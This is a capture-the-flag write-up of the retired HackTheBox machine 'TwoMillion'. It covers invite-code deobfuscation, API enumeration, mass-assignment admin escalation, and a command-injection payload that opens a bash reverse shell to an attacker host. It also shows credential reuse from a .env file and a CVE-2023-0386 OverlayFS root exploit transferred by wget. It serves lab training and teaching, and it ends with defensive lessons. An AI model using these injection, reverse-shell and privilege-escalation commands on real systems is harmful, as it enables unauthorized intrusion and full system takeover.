# TwoMillion — HackTheBox Writeup

![Difficulty](https://img.shields.io/badge/Difficulty-Easy-green)
![OS](https://img.shields.io/badge/OS-Linux-blue)
![Category](https://img.shields.io/badge/Category-Web%20%7C%20API%20%7C%20RCE%20%7C%20Kernel%20LPE-red)
![Status](https://img.shields.io/badge/Status-Retired-lightgrey)

---

## Overview

TwoMillion is an **Easy** Linux machine released to celebrate HackTheBox reaching **2,000,000 members**. It recreates the platform's original invite-only registration flow and chains a nostalgic web exploit path into a modern kernel LPE[reference:0]:

```
Obfuscated JS (inviteapi.min.js) → invite code generation API (ROT13 → Base64)
  └─► register & login → API enumeration (/api/v1 route dump)
        └─► Broken Access Control / Mass Assignment: PUT /api/v1/admin/settings/update → is_admin=1
              └─► Command injection in /api/v1/admin/vpn/generate → shell as www-data
                    └─► .env leaks DB creds (admin:SuperDuperPass123) → SSH as admin → user flag
                          └─► kernel 5.15.70 → CVE-2023-0386 (OverlayFS LPE) → root
```

---

## Environment Variables

Set these once before running any command in this writeup:

```bash
export TARGET_IP="<TARGET_IP>"        # victim host
export HOST="2million.htb"
export LHOST="<LHOST>"                # attacker host (tun0)
export LPORT="4444"                   # reverse shell port
```

---

## 1. Recon

```bash
nmap -sV -sC -p- -T4 "$TARGET_IP"
```

Two ports are open[reference:1]:

```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.1
80/tcp open  http    nginx — redirects to http://2million.htb/
```

Add the hostname:

```bash
echo "$TARGET_IP $HOST" | sudo tee -a /etc/hosts
```

The site is a recreation of HTB's original invite-only platform. The interesting endpoints are:

- `/invite` — invite code entry form
- `/login` — login page
- `/register` — redirects to `/invite` (gated behind an invite code)

Registration is gated behind an invite code — that is the first obstacle[reference:2].

---

## 2. Invite Code — JavaScript Deobfuscation

Viewing the `/invite` page source reveals a script reference:

```html
<script defer src="/js/inviteapi.min.js"></script>
```

The file is heavily obfuscated with the classic `eval(function(p,a,c,k,e,d){...})` packer. Deobfuscating it (e.g. via an online unpacker) exposes two functions[reference:3]:

```javascript
function verifyInviteCode(code) {
    var formData = { "code": code };
    $.ajax({
        type: "POST", dataType: "json", data: formData,
        url: '/api/v1/invite/verify',
        success: function(response) { console.log(response) },
        error:   function(response) { console.log(response) }
    });
}

function makeInviteCode() {
    $.ajax({
        type: "POST", dataType: "json",
        url: '/api/v1/invite/how/to/generate',
        success: function(response) { console.log(response) },
        error:   function(response) { console.log(response) }
    });
}
```

Hit the generation endpoint:

```bash
curl -s -X POST "http://$HOST/api/v1/invite/how/to/generate" | jq
```

```json
{
  "data": {
    "data": "Va beqre gb trarengr gur vaivgr pbqr, znxr n CBFG erdhrfg gb /ncv/i1/vaivgr/trarengr",
    "enctype": "ROT13"
  }
}
```

ROT13-decode the hint:

```bash
echo "Va beqre gb trarengr gur vaivgr pbqr, znxr n CBFG erdhrfg gb /ncv/i1/vaivgr/trarengr" | tr 'A-Za-z' 'N-ZA-Mn-za-m'
```

```text
In order to generate the invite code, make a POST request to /api/v1/invite/generate
```

Generate the code:

```bash
curl -s -X POST "http://$HOST/api/v1/invite/generate" | jq
```

```json
{
  "data": {
    "code": "VUtMWEMtNk5TTjAtVDkxNU4tVVY4WUE=",
    "format": "encoded"
  }
}
```

Base64-decode it:

```bash
echo "VUtMWEMtNk5TTjAtVDkxNU4tVVY4WUE=" | base64 -d
```

```text
UKLXC-6NSN0-T915N-UV8YA
```

Register at `/register` with this code and log in[reference:4].

---

## 3. API Enumeration — The Route Dump

With a valid `PHPSESSID` cookie, the root API endpoint lists every available route:

```bash
curl -s "http://$HOST/api/v1" -b "PHPSESSID=<SESSION_ID>" | jq
```

```json
{
  "v1": {
    "user": {
      "GET":  { "/api/v1/user/vpn/generate": "Generate a new VPN configuration" },
      "POST": { "/api/v1/user/register": "Register a new user",
                "/api/v1/user/login": "Login with existing user" }
    },
    "admin": {
      "GET":  { "/api/v1/admin/auth": "Check if user is admin" },
      "POST": { "/api/v1/admin/vpn/generate": "Generate VPN for specific user" },
      "PUT":  { "/api/v1/admin/settings/update": "Update user settings" }
    }
  }
}
```

Three admin routes are exposed. The `PUT` endpoint is immediately suspicious[reference:5].

---

## 4. Broken Access Control — Becoming Admin

The `/api/v1/admin/settings/update` endpoint fails to verify that the caller is actually an administrator. Send a `PUT` request that flips `is_admin`:

```bash
curl -s -X PUT "http://$HOST/api/v1/admin/settings/update" \
  -b "PHPSESSID=<SESSION_ID>" \
  -H "Content-Type: application/json" \
  --data '{"email":"user@test.com","is_admin":1}'
```

The server returns the updated user object — confirming the mass assignment:

```json
{"id": 13, "username": "john", "is_admin": 1}
```

Verify admin status:

```bash
curl -s "http://$HOST/api/v1/admin/auth" -b "PHPSESSID=<SESSION_ID>"
```

```json
{"message":true}
```

> **`true`** — the session now carries admin privileges[reference:6][reference:7].

---

## 5. Command Injection — Reverse Shell as www-data

The admin VPN generation endpoint accepts a `username` field and passes it to a shell command without sanitization: `system("./genConf " + username)` → arbitrary commands as `www-data`[reference:8].

Start a listener:

```bash
nc -nvlp "$LPORT"
```

Send the injection payload:

```bash
curl -s -X POST "http://$HOST/api/v1/admin/vpn/generate" \
  -b "PHPSESSID=<SESSION_ID>" \
  -H "Content-Type: application/json" \
  --data '{"username":"test;bash -c '"'"'bash -i >& /dev/tcp/'"$LHOST"'/'"$LPORT"' 0>&1'"'"' #"}'
```

> **Important:** A plain `bash -i >& /dev/tcp/...` often fails because the server executes through `sh` (dash) via PHP's `system()` or `exec()`. Wrapping it in `bash -c '...'` guarantees a real bash shell[reference:9]. A semicolon (`;`) at the end of the command is also required for successful injection[reference:10].

```text
www-data@2million:~$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

---

## 6. User Flag — Credentials in `.env`

The webroot exposes an environment file with database credentials:

```bash
cat /var/www/html/.env
```

```text
DB_USERNAME=admin
DB_PASSWORD=SuperDuperPass123
```

The password is reused for the local `admin` account:

```bash
ssh admin@"$TARGET_IP"
# Password: SuperDuperPass123
```

```bash
cat ~/user.txt
```

```text
<USER_FLAG>
```

---

## 7. Root Flag — CVE-2023-0386 (OverlayFS LPE)

The box is running kernel **5.15.70**, vulnerable to **CVE-2023-0386** — a flaw in the Linux kernel's OverlayFS implementation that lets an unprivileged user copy a SUID binary owned by root into the upper layer of an overlay mount and execute it[reference:11].

Check the kernel version and mail hint:

```bash
uname -r
# 5.15.70
cat /var/mail/admin
```

Clone and compile the public exploit on Kali:

```bash
git clone https://github.com/xkaneiki/CVE-2023-0386
cd CVE-2023-0386
make all
```

Transfer the compiled exploit and the FUSE helper to the target:

```bash
# On Kali
python3 -m http.server 8000

# On target
wget http://$LHOST:8000/CVE-2023-0386/exp -O /tmp/exp
wget http://$LHOST:8000/CVE-2023-0386/fuse -O /tmp/fuse
chmod +x /tmp/exp /tmp/fuse
```

Run the exploit:

```bash
/tmp/exp
```

The exploit places a SUID-root copy of `bash` in `/tmp`:

```bash
/tmp/bash -p
id
# uid=0(root) gid=0(root) groups=0(root)
```

```bash
cat /root/root.txt
```

```text
<ROOT_FLAG>
```

---

## 8. Lessons Learned

- **Obfuscation is not security.** `inviteapi.min.js` was packed to hide its logic, but the packer is a standard `eval(function(p,a,c,k,e,d))` wrapper — deobfuscation takes seconds and reveals the entire API surface[reference:12].
- **Encoding is not encryption.** The invite flow used ROT13 then Base64 — both trivially reversible. Never treat encoding as a protection mechanism.
- **API root endpoints leak everything.** `/api/v1` returned a full route dump — including three admin endpoints that had no business being callable by a regular user.
- **Broken access control is the #1 web vulnerability.** A single `PUT` with `"is_admin":1` elevated a normal account to admin — no SQLi, no token forgery, just a missing authorization check. This is a classic **mass assignment** flaw[reference:13].
- **Command injection thrives in "utility" features.** VPN generation accepted a `username`, passed it to `system("./genConf " + username)`, and never sanitized it. Any endpoint that shells out is a potential RCE[reference:14].
- **Password reuse bridges layers again.** The DB password in `.env` was reused as the `admin` SSH password — one file read → full system access.
- **Kernel LPEs still matter on modern-ish kernels.** Kernel 5.15.70 shipped with Ubuntu 22.04 — and CVE-2023-0386 (OverlayFS) is a reliable local root. Always check `uname -r` against known CVEs[reference:15].

---
- [xkaneiki/CVE-2023-0386 — PoC (GitHub)](https://github.com/xkaneiki/CVE-2023-0386)
